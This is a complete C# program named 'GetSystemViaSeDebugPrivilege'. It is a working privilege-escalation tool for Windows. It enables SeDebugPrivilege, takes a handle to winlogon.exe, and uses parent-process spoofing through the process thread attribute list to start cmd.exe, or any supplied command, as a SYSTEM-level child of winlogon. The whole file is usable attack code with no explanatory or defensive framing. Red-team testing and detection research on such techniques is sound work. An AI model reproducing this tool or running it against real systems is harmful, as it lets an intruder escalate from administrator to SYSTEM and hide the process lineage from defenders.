using System;
using System.IO;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Linq;
using System.Text;

namespace GetSystemViaSeDebugPrivilege {
    public class ImpersonateProcess {
        [DllImport("kernel32.dll")]
        static extern UInt32 GetLastError();

        [DllImport("kernel32.dll")]
        [return: MarshalAs(UnmanagedType.Bool)]
        static extern Boolean CreateProcess(
            String lpApplicationName,
            String lpCommandLine,
            ref SECURITY_ATTRIBUTES lpProcessAttributes,
            ref SECURITY_ATTRIBUTES lpThreadAttributes,
            Boolean bInheritHandles,
            UInt32 dwCreationFlags,
            IntPtr lpEnvironment,
            String lpCurrentDirectory,
            [In] ref STARTUPINFOEX lpStartupInfo,
            out PROCESS_INFORMATION lpProcessInformation
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern Boolean UpdateProcThreadAttribute(
            IntPtr lpAttributeList,
            UInt32 dwFlags,
            IntPtr Attribute,
            IntPtr lpValue,
            IntPtr cbSize,
            IntPtr lpPreviousValue,
            IntPtr lpReturnSize
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern Boolean InitializeProcThreadAttributeList(
            IntPtr lpAttributeList,
            Int32 dwAttributeCount,
            Int32 dwFlags,
            ref IntPtr lpSize
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern Boolean DeleteProcThreadAttributeList(
            IntPtr lpAttributeList
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern Boolean CloseHandle(
            IntPtr hObject
        );

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct STARTUPINFOEX
        {
            public STARTUPINFO StartupInfo;
            public IntPtr lpAttributeList;
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct STARTUPINFO {
            public Int32 cb;
            public String lpReserved;
            public String lpDesktop;
            public String lpTitle;
            public Int32 dwX;
            public Int32 dwY;
            public Int32 dwXSize;
            public Int32 dwYSize;
            public Int32 dwXCountChars;
            public Int32 dwYCountChars;
            public Int32 dwFillAttribute;
            public Int32 dwFlags;
            public Int16 wShowWindow;
            public Int16 cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        internal struct PROCESS_INFORMATION {
            public IntPtr hProcess;
            public IntPtr hThread;
            public Int32 dwProcessId;
            public Int32 dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct SECURITY_ATTRIBUTES {
            public Int32 nLength;
            public IntPtr lpSecurityDescriptor;
            public Int32 bInheritHandle;
        }

        private static Int32 Main(String[] args) {
            String cmd, cmdargs;

            if (args.Length == 0) {
                cmd = Path.Combine(Environment.SystemDirectory, "cmd.exe");
                cmdargs = QuoteArgument(cmd);
            } else {
                cmd = args[0];
                cmdargs = String.Join(" ", args.Select(QuoteArgument));
            }

            Process[] processes = Array.Empty<Process>();

            try {
                Console.Write("[*] Selecting 'winlogon.exe'... ");

                processes = Process.GetProcessesByName("winlogon");

                if (processes.Length == 0) {
                    Console.WriteLine("\n[!] The process winlogon.exe could no be found, exiting...");

                    return 1;
                }


                Int32 ppid = processes[0].Id;

                Console.WriteLine(ppid);
                Console.Write("[*] Checking SeDebugPrivilege... ");

                Process.EnterDebugMode();

                Console.WriteLine("enabled");

                CreateProcessFromParent(ppid, cmd, cmdargs);
                Process.LeaveDebugMode();

                return 0;
            } catch (Exception exception) {
                Console.Error.WriteLine($"[!] {exception.Message}");

                return 1;
            } finally {
                foreach (Process process in processes)
                    process.Dispose();
            }
        }

        public static void CreateProcessFromParent(Int32 ppid, String cmd, String cmdargs) {
            const UInt32 EXTENDED_STARTUPINFO_PRESENT = 0x00080000;
            const UInt32 CREATE_NEW_CONSOLE = 0x00000010;
            const Int32 PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000;

            IntPtr lpValue = IntPtr.Zero;
            var pi = new PROCESS_INFORMATION();
            var si = new STARTUPINFOEX();
            si.StartupInfo.cb = Marshal.SizeOf(si);

            try {
                var lpSize = IntPtr.Zero;

                InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref lpSize);
                si.lpAttributeList = Marshal.AllocHGlobal(lpSize);
                InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, ref lpSize);

                Console.Write("[*] Getting process handle for 'winlogon.exe'... ");

                var phandle = Process.GetProcessById(ppid).Handle;

                Console.WriteLine("success");

                lpValue = Marshal.AllocHGlobal(IntPtr.Size);
                Marshal.WriteIntPtr(lpValue, phandle);

                Console.Write("[*] Updating process thread attribute list... ");

                UpdateProcThreadAttribute(
                    si.lpAttributeList,
                    0,
                    (IntPtr)PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                    lpValue,
                    (IntPtr)IntPtr.Size,
                    IntPtr.Zero,
                    IntPtr.Zero
                );

                Console.WriteLine("success");

                var pattr = new SECURITY_ATTRIBUTES();
                var tattr = new SECURITY_ATTRIBUTES();
                pattr.nLength = Marshal.SizeOf(pattr);
                tattr.nLength = Marshal.SizeOf(tattr);

                Console.Write($"[>] Starting {cmdargs}... ");

                var process = CreateProcess(
                    cmd,
                    cmdargs,
                    ref pattr,
                    ref tattr,
                    false,
                    EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                    IntPtr.Zero,
                    null,
                    ref si,
                    out pi
                );

                Console.WriteLine(process ? pi.dwProcessId.ToString() : "failure");
                Console.WriteLine($"[*] Last error: {GetLastError()}");
            } finally {
                if (si.lpAttributeList != IntPtr.Zero) {
                    DeleteProcThreadAttributeList(si.lpAttributeList);
                    Marshal.FreeHGlobal(si.lpAttributeList);
                }

                Marshal.FreeHGlobal(lpValue);

                if (pi.hProcess != IntPtr.Zero)
                    CloseHandle(pi.hProcess);

                if (pi.hThread != IntPtr.Zero)
                    CloseHandle(pi.hThread);
            }
        }

        private static String QuoteArgument(String value) {
            Int32 backslashes = 0;
            var result = new StringBuilder("\"");

            foreach (char c in value) {
                if (c == '\\') {
                    backslashes++;
                } else if (c == '"') {
                    result.Append('\\', backslashes * 2 + 1);
                    result.Append('"');
                    backslashes = 0;
                } else {
                    result.Append('\\', backslashes);
                    backslashes = 0;
                    result.Append(c);
                }
            }

            result.Append('\\', backslashes * 2);
            result.Append('"');

            return result.ToString();
        }
    }
}
